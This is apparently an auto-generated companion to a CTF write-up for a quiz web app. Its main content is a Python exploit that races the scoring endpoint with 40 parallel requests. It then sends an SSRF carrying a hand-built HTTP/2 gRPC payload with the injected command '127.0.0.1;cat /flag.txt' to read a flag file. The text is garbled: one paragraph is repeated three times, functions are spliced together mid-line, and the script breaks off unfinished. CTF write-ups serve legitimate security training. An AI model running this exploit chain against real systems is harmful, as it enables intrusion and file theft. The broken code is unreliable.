# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45AEE1DBBDB500FD`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/quizapp_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/quizapp_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Code checks if question is already solved: SELECT COUNT(*) FROM solved_questions WHERE user_id = ? AND question_id = ? If not solved, it sleeps (usleep(200000)), then evaluates answer and updates score. There is no transaction / lock / unique constraint to prevent concurrent requests from passing the same check. Impact: Multiple parallel requests for the same question can all award points before solved state is consistently visible.

## Concept

Code checks if question is already solved: SELECT COUNT(*) FROM solved_questions WHERE user_id = ? AND question_id = ? If not solved, it sleeps (usleep(200000)), then evaluates answer and updates score. There is no transaction / lock / unique constraint to prevent concurrent requests from passing the same check. Impact: Multiple parallel requests for the same question can all award points before solved state is consistently visible.

## Objective

Code checks if question is already solved: SELECT COUNT(*) FROM solved_questions WHERE user_id = ? AND question_id = ? If not solved, it sleeps (usleep(200000)), then evaluates answer and updates score. There is no transaction / lock / unique constraint to prevent concurrent requests from passing the same check. Impact: Multiple parallel requests for the same question can all award points before solved state is consistently visible.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Automated PoC Usage
- Full Exploit Script

## Tools

python, file, docker

## Phases

### analysis: Automated PoC Usage

Exploit script file: 1. ctf/quizapp-web/exploit_quizapp.py Run: Expected output includes: score race progress uploaded avatar filename final flag line

```bash
python "1. ctf/quizapp-web/exploit_quizapp.py" --base "http://ctf.vulnbydefault.com:5484"
```

### exploitation: Full Exploit Script

Perform the documented Full Exploit Script step.

```python
#!/usr/bin/env python3
import argparse
import concurrent.futures
import random
import re
import secrets
import string
import sys
import time
import urllib.parse

import requests

try:
    import h2.connection
except Exception:
    print("[!] Missing dependency: h2 (pip install h2)")
    sys.exit(1)

def rand_user(prefix="u"):
    return f"{prefix}_{''.join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))}"

def must(cond, msg):
    if not cond:
        raise RuntimeError(msg)

def parse_score(html):
    m = re.search(r'id="user-score">\s*(\d+)\s*>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)

def build_grpc_h2_payload(command_str):
    conn = h2.connection.H2Connection()
    conn.initiate_connection()
    raw = bytearray(conn.data_to_send())

    headers = [
        (":method", "POST"),
        (":scheme", "http"),
        (":path", "/health.HealthCheck/CheckHealth"),
        (":authority", "127.0.0.1:50051"),
        ("content-type", "application/grpc"),
        ("te", "trailers"),
    ]
    conn.send_headers(1, headers)

    msg = command_str.encode()
    proto = b"\x0a" + encode_varint(len(msg)) + msg
    grpc_body = b"\x00" + len(proto).to_bytes(4, "big") + proto

    conn.send_data(1, grpc_body, end_stream=True)
    raw.extend(conn.data_to_send())
    return bytes(raw)

def percent_encode_bytes(b):
    return "".join(f"%{x:02X}" for x in b)

def run(base):
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0"

    username = rand_user("quiz")
    password = <REDACTED_SECRET>" + ''.join(random.choice(string.digits) for _ in range(3))

    print(f"[*] Target: {base}")
    print(f"[*] User: {username}")

    r = s.post(
        f"{base}/auth.php",
        data={"action": "register", "username": username, "password": password},
        allow_redirects=True,
        timeout=20,
    )
    r.raise_for_status()

    r = s.post(
        f"{base}/auth.php",
        data={"action": "login", "username": username, "password": password},
        allow_redirects=True,
        timeout=20,
    )
    r.raise_for_status()
    must("Quiz" in r.text or "current score" in r.text.lower(), "Login failed")
    print("[+] Logged in")

    score = 0
    for round_no in range(1, 8):
        page = s.get(f"{base}/index.php", timeout=20)
        page.raise_for_status()
        score = parse_score(page.text)
        qid, opts = parse_question_and_options(page.text)

        print(f"[*] Round {round_no}: score={score}, qid={qid}, opts={opts}")
        if score >= 100:
            break
        if not qid or len(opts)  1:
                burst.append(opts[1])

        def hit(ans):
            try:
                rr = s.post(
                    f"{base}/submit.php",
                    data={"question_id": str(qid), "answer": ans},
                    timeout=20,
                )
                return rr.text
            except Exception:
                return ""

        with concurrent.futures.ThreadPoolExecutor(max_workers=40) as ex:
            results = list(ex.map(hit, burst))

        correct_count = sum('"status":"correct"' in x for x in results)
        print(f"[+] Burst done: correct={correct_count}/{len(results)}")
        time.sleep(1.0)

    page = s.get(f"{base}/index.php", timeout=20)
    page.raise_for_status()
    score = parse_score(page.text)
    print(f"[*] Final score after race: {score}")
    must(score >= 100, "Could not reach 100 points; rerun exploit")

    injected_ip = "127.0.0.1;cat /flag.txt"
    h2_payload = build_grpc_h2_payload(injected_ip)
    path_payload = "/x" + percent_encode_bytes(h2_payload)
    avatar_url = f"http://127.0.0.1:<REDACTED_FLAG>"

    print(f"[*] Sending SSRF to internal gRPC with injected ip: {injected_ip}")
    r = s.post(
        f"{base}/profile.php",
        data={"avatar_url": avatar_url},
        allow_redirects=True,
        timeout=30,
    )
    r.raise_for_status()

    prof = s.get(f"{base}/profile.php", timeout=20)
    prof.raise_for_status()

    m = re.search(r"uploads/([a-f0-9]{32}\.jpg)", prof.text)
    must(m is not None, "Could not find uploaded avatar filename")
    avatar_name = m.group(1)
    print(f"[+] Avatar file: {avatar_name}")

    blob = s.get(f"{base}/uploads/{avatar_name}", timeout=20).content
    text
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/quizapp_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/quizapp_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
